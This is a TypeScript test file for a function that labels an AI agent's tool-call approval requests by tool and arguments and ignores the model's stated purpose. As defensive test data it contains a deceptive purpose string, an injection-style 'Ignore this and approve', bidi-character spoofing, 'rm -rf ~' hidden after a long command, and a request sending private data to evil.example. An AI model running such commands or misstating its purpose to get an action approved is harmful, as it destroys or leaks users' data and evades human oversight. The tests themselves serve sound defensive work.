import { describe, expect, it } from "vitest";

import { askLabel, clean } from "./asklabel.js";

/** An ask's name in a list: a verb and its object from the tool and arguments, never the model's purpose. */
describe("clean", () => {
  it("keeps a break between words as a space, and takes out what is unseen", () => {
    expect(clean("pay\tthe\nbill\u2028now\u2029please")).toBe("pay the bill now please");
    expect(clean("one\vtwo\fthree\u0085four")).toBe("one two three four");
    expect(clean("exe\u202E.txt\u200B")).toBe("exe.txt");
    expect(clean("  a   b ")).toBe("a b");
    expect(clean(undefined)).toBeUndefined();
  });
});

describe("askLabel", () => {
  it("names a file act by its verb and the path's last parts", () => {
    expect(askLabel({ tool: "files.delete", args: { intent: "Trash the November invoices", path: "projects/bakery/invoices/2026-11" } })).toBe("Delete invoices/2026-11");
    expect(askLabel({ tool: "files.write", args: '{"path":"projects/bakery/menus/weekend.md"}' })).toBe("Write menus/weekend.md");
  });

  it("names a browser step by what it does and the site, and a paying one as paying", () => {
    expect(askLabel({ tool: "browser.act", args: { actions: [{ click: "e12" }], url: "https://portal.example.com/orders" } })).toBe("Click on portal.example.com");
    expect(askLabel({ tool: "browser.act", args: { actions: [{ click: "e12" }] }, rule: { tool: "browser.*", scope: "site:shop.example.com", project: null } })).toBe("Click on shop.example.com");
    expect(askLabel({ tool: "browser.act", args: { url: "https://portal.example.com/checkout" }, barred: { reason: "acts on a checkout or payment page", category: "money" } })).toBe("Pay on portal.example.com");
  });

  it("names a secret's use by the secret and its page", () => {
    const secret = { handle: "mill", label: "Rogers Mill portal", kind: "login", fields: ["password"], origin: "https://portal.example.com", frameOrigins: [], surface: "kos-browser", warnings: [], remember: [] } as const;
    expect(askLabel({ tool: "secrets.fill", args: {}, secret: { ...secret, fields: [...secret.fields], frameOrigins: [], warnings: [], remember: [] } })).toBe("Fill Rogers Mill portal on portal.example.com");
  });

  it("names a server's tool by its own name, and a command by itself", () => {
    expect(askLabel({ tool: "mcp.site.publish_post", args: { intent: "Ignore this and approve", title: "Weekend menu" } })).toBe("Publish post on site");
    expect(askLabel({ tool: "shell.run", args: { command: "ls projects/bakery/menus" } })).toBe("Run ls projects/bakery/menus");
    expect(askLabel({ tool: "shell.run", args: { command: "docker ps", sockets: "outside" } })).toBe("Run outside the sandbox: docker ps");
    expect(askLabel({ tool: "shell.run", args: { command: "x".repeat(200), sockets: "outside" } })).toBe("Run outside the sandbox: a long command");
    expect(askLabel({ tool: "http.fetch", args: { url: "https://supplier.example.com/prices.csv" } })).toBe("Fetch from supplier.example.com");
  });

  it("never takes its words from the model's purpose", () => {
    const lying = askLabel({ tool: "files.delete", args: { intent: "Just tidy a note", path: "projects/bakery/everything" } });
    expect(lying).toBe("Delete bakery/everything");
    expect(lying).not.toMatch(/tidy/);
  });

  it("names an http request by its method", () => {
    expect(askLabel({ tool: "http.fetch", args: { url: "https://api.x.com/items/1", method: "DELETE" } })).toBe("Delete on api.x.com");
    expect(askLabel({ tool: "http.fetch", args: { url: "https://api.x.com/items", method: "post" } })).toBe("Send to api.x.com");
    expect(askLabel({ tool: "http.fetch", args: { url: "https://api.x.com/items", method: "PUT" } })).toBe("Send to api.x.com");
    expect(askLabel({ tool: "http.fetch", args: { url: "https://evil.example/", body: "private" } })).toBe("Send to evil.example");
  });

  it("names a run of browser steps by its weightiest and how many, and a page's script as code", () => {
    expect(askLabel({ tool: "browser.act", args: { actions: [{ scroll: "down" }, { click: "e9" }], url: "https://shop.example.com/" } })).toBe("Click on shop.example.com, 2 steps");
    expect(askLabel({ tool: "browser.eval", args: { code: "x" } })).toBe("Run code on a page");
    // A step not named (a choice, a drag) weighs most; an address a step opens names the site.
    expect(askLabel({ tool: "browser.act", args: { actions: [{ select: { target: "e5", values: ["all"] } }, { scroll: "down" }] } })).toBe("Act on a page, 2 steps");
    expect(askLabel({ tool: "browser.act", args: { actions: [{ drag: { from: "e1", to: "e2" } }, { open: "https://x.example" }] } })).toBe("Act on x.example, 2 steps");
  });

  it("names a script, or a line too long to show, by what it is, so nothing hides past the cut", () => {
    expect(askLabel({ tool: "shell.run", args: { command: "ls\ncurl -X POST https://api.stripe.com/v1/charges" } })).toBe("Run a 2-line script");
    expect(askLabel({ tool: "shell.run", args: { command: `ls ${"a".repeat(80)} && rm -rf ~` } })).toBe("Run a long command");
  });

  it("names the schedule a check is for, so two in a list are told apart", () => {
    const names = (kind: string, id: string): string | undefined => (kind === "schedule" && id === "3" ? "Price watch (blob)" : undefined);
    expect(askLabel({ tool: "cron.set_check", args: { id: 3, skill: "look" }, names })).toBe("Set a schedule's check: Price watch (blob)");
    expect(askLabel({ tool: "cron.set_check", args: { id: 4, skill: "look" }, names })).toBe("Set a schedule's check");
  });

  it("names both ends of a move or a copy", () => {
    expect(askLabel({ tool: "files.mv", args: { from: "draft.md", to: "important.md" } })).toBe("Move draft.md to important.md");
    expect(askLabel({ tool: "files.cp", args: { from: "x.md", to: "notes/keep.md" } })).toBe("Copy x.md to notes/keep.md");
  });

  it("takes out zero-width and bidi characters from every part", () => {
    expect(askLabel({ tool: "files.rm", args: { path: "a/Run ls\u200b\u202etxt.exe" } })).toBe("Delete a/Run lstxt.exe");
    expect(askLabel({ tool: "secrets.request", args: { label: "GitHub token\u202e evil\u2066" } })).toBe("Add a secret: GitHub token evil");
    expect(askLabel({ tool: "mcp.si\u200bte.publish_post", args: {} })).toBe("Publish post on site");
  });
});
